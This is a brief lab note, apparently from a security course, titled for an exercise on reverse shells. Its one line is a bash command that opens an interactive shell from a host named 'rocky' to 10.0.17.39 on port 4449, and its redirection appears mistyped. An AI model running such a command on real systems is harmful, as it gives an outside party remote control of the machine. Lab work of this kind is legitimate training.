# Lab 8.2 Reverse Shells

Creating a reverse shell from rocky: 

`` /bin/bash -i >& /dev/tcp/10.0.17.39/4449 ->&1 ``